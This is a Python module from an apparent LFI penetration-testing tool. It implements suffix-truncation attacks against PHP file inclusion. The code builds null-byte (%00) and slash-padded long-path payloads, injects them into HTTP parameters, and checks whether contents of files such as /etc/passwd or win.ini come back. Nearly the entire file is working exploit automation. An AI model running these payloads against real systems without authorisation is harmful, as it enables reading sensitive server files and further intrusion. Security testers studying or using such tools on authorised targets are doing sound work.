# BTteaLFI
# Copyright (C) 2024-2027 BTtea
#
# This file is licensed under GPLv2. See LICENSE.txt for details.

import re

from lib.techniques.base import BaseTechnique, Finding
from lib.payloads import load_payloads
from lib.logger import ask_question

_DRIVE_RE = re.compile(r'^[A-Za-z]:')


class SuffixTruncationTechnique(BaseTechnique):
    """Suffix truncation bypasses server-appended file extensions.

    When the server does ``include($_GET['page'] . '.php')``, the appended
    suffix can be stripped by:

    1. **Null byte** (``%00``): works on PHP < 5.3.4.
    2. **Long path truncation**: the OS silently truncates paths beyond
       its maximum length — 4096 bytes on Linux, 256 bytes on Windows.
       Padding the path with ``/.`` (Linux) or ``.`` (Windows) repetitions
       pushes the appended suffix past the limit.
       Tests from MAX down to MIN (configurable via ``--st-range``).
    """

    technique_id = 'ST'
    technique_name = 'suffix truncation'

    # Default ranges: (max, min)
    LINUX_DEFAULT_RANGE = (4096, 4000)
    WINDOWS_DEFAULT_RANGE = (256, 100)
    WINDOWS_MAX_PATH = 256

    def test(self, parts, injection_index, http_method, param_label=None):
        param_name = param_label or f'#{injection_index + 1}*'
        cfg = self.config

        for os_name, path_type, entry in load_payloads(
                cfg.os_type, cfg.backend_app, cfg.level):
            if path_type != 'absolute_path':
                continue

            # --- Strategy 1: Null byte truncation (%00) ---
            result = self._test_null_byte(
                entry, injection_index, parts, http_method, param_name, cfg, os_name)
            if result == 'Q':
                return 'Q'
            if isinstance(result, Finding):
                return result

            # --- Strategy 2: Long path truncation (range iteration) ---
            result = self._test_long_path(
                entry, injection_index, parts, http_method, param_name, cfg, os_name)
            if result == 'Q':
                return 'Q'
            if isinstance(result, Finding):
                return result

        return None

    def _traversal_prefix(self, cfg):
        if cfg.found_absolute:
            return ''
        if cfg.found_move:
            return '../' * cfg.found_move
        return ''

    def _test_null_byte(self, entry, idx, parts, http_method, param_name, cfg, os_name):
        prefix = self._traversal_prefix(cfg)
        if prefix and _DRIVE_RE.match(entry.path):
            path = _DRIVE_RE.sub('', entry.path).lstrip('/')
        else:
            path = entry.path.lstrip('/') if prefix else entry.path
        base = prefix + path
        null_payload = base + '%00'
        msg = f"testing null byte truncation on '{entry.path}'"
        if self._should_skip(msg):
            return None
        self.logger.info(msg)

        resp, _ = self._inject_payload(null_payload, idx, parts, http_method)
        if resp == 'Q':
            return 'Q'
        if resp and resp != '' and self._check_response(resp):
            if entry.content in resp.body:
                self.logger.info(
                    f"{http_method} parameter '{param_name}' is vulnerable to "
                    f"null byte truncation, allowing access to '{entry.path}'.",
                    bold=True)
                self._detect_os(cfg, os_name)
                return Finding(
                    http_method=http_method,
                    param_name=param_name,
                    technique_type='null byte truncation',
                    payload=null_payload,
                    move=0,
                )
        return None

    def _test_long_path(self, entry, idx, parts, http_method, param_name, cfg, os_name):
        # Skip payloads without path separators — truncation needs slashes to pad
        if os_name == 'linux' and '/' not in entry.path:
            return None
        if os_name == 'windows' and '/' not in entry.path and '\\' not in entry.path:
            return None

        high, low = self._get_range(cfg, os_name)
        if high is None:
            return None

        msg = (f"testing long path truncation on '{entry.path}' "
               f"({os_name}, {high} to {low} slashes)")
        if self._should_skip(msg):
            return None

        self.logger.info(msg)

        prefix = self._traversal_prefix(cfg)
        pad_path = entry.path
        if prefix and _DRIVE_RE.match(entry.path):
            pad_path = _DRIVE_RE.sub('', entry.path).lstrip('/')

        for length in range(high, low - 1, -1):
            if os_name == 'linux':
                padded = self._pad_linux(pad_path, length)
            else:
                padded = self._pad_windows(pad_path, length)

            if prefix:
                padded = prefix + padded

            self.logger.debug(
                f"testing truncation with {length} slashes on '{entry.path}'")

            resp, _ = self._inject_payload(padded, idx, parts, http_method)
            if resp == 'Q':
                return 'Q'
            if resp == '' or resp is None:
                continue
            if not self._check_response(resp):
                continue

            if entry.content in resp.body:
                self.logger.info(
                    f"{http_method} parameter '{param_name}' is vulnerable to "
                    f"long path truncation ({length} slashes), "
                    f"allowing access to '{entry.path}'.", bold=True)
                self._detect_os(cfg, os_name)
                return Finding(
                    http_method=http_method,
                    param_name=param_name,
                    technique_type=f'path truncation ({length} slashes)',
                    payload=padded,
                    move=0,
                )

        return None

    def _get_range(self, cfg, os_name):
        """Determine the test range (high, low) for the given OS.

        Returns (high, low) or (None, None) if the user chose to skip.
        """
        if cfg.st_range:
            high, low = cfg.st_range

            # Warn if range exceeds Windows limit on a Windows target
            if os_name == 'windows' and high > self.WINDOWS_MAX_PATH:
                range_str = f'{high}-{low}'
                answer = ask_question(
                    f"Windows backend detected, but the specified test range "
                    f"'--st-range {range_str}' exceeds the Windows file name "
                    f"length limit (0-{self.WINDOWS_MAX_PATH}). "
                    f"Continue testing? [Y/n] ",
                    ['Y', 'n'], 'Y',
                    batch=cfg.batch, answers=cfg.answers)
                if answer == 'n':
                    self.logger.info(
                        "Skipping long path truncation for Windows "
                        "(range exceeds limit).")
                    return (None, None)

            return (high, low)

        # Use OS-specific defaults
        if os_name == 'linux':
            return self.LINUX_DEFAULT_RANGE
        else:
            return self.WINDOWS_DEFAULT_RANGE

    def _pad_linux(self, path, slash_count):
        """Pad a Linux path by inserting slashes at the first ``/`` found.

        ``/etc/passwd``  → ``////...(4096 slashes)...////etc/passwd``
        ``etc/passwd``   → ``etc////...(4096 slashes)...////passwd``
        """
        idx = path.index('/')
        return path[:idx] + '/' * slash_count + path[idx + 1:]

    def _pad_windows(self, path, slash_count):
        r"""Pad a Windows path by inserting slashes at the first separator found.

        ``C:/Windows/win.ini``   → ``C:///...///Windows/win.ini``
        ``C:\Windows\win.ini``   → ``C:\\\...\\\Windows\win.ini``
        ``windows/win.ini``      → ``windows///...///win.ini``
        ``windows\win.ini``      → ``windows\\\...\\\win.ini``
        """
        slash_pos = path.find('/')
        backslash_pos = path.find('\\')

        if backslash_pos != -1 and (slash_pos == -1 or backslash_pos < slash_pos):
            idx, sep = backslash_pos, '\\'
        else:
            idx, sep = slash_pos, '/'

        return path[:idx] + sep * slash_count + path[idx + 1:]

    def _detect_os(self, cfg, os_name):
        if cfg.os_type == 'all':
            detected = os_name.capitalize()
            self.logger.info(
                f"Detected that the backend system is likely '{detected}'. "
                f"Switching payloads to {detected}.", bold=True)
            cfg.os_type = os_name
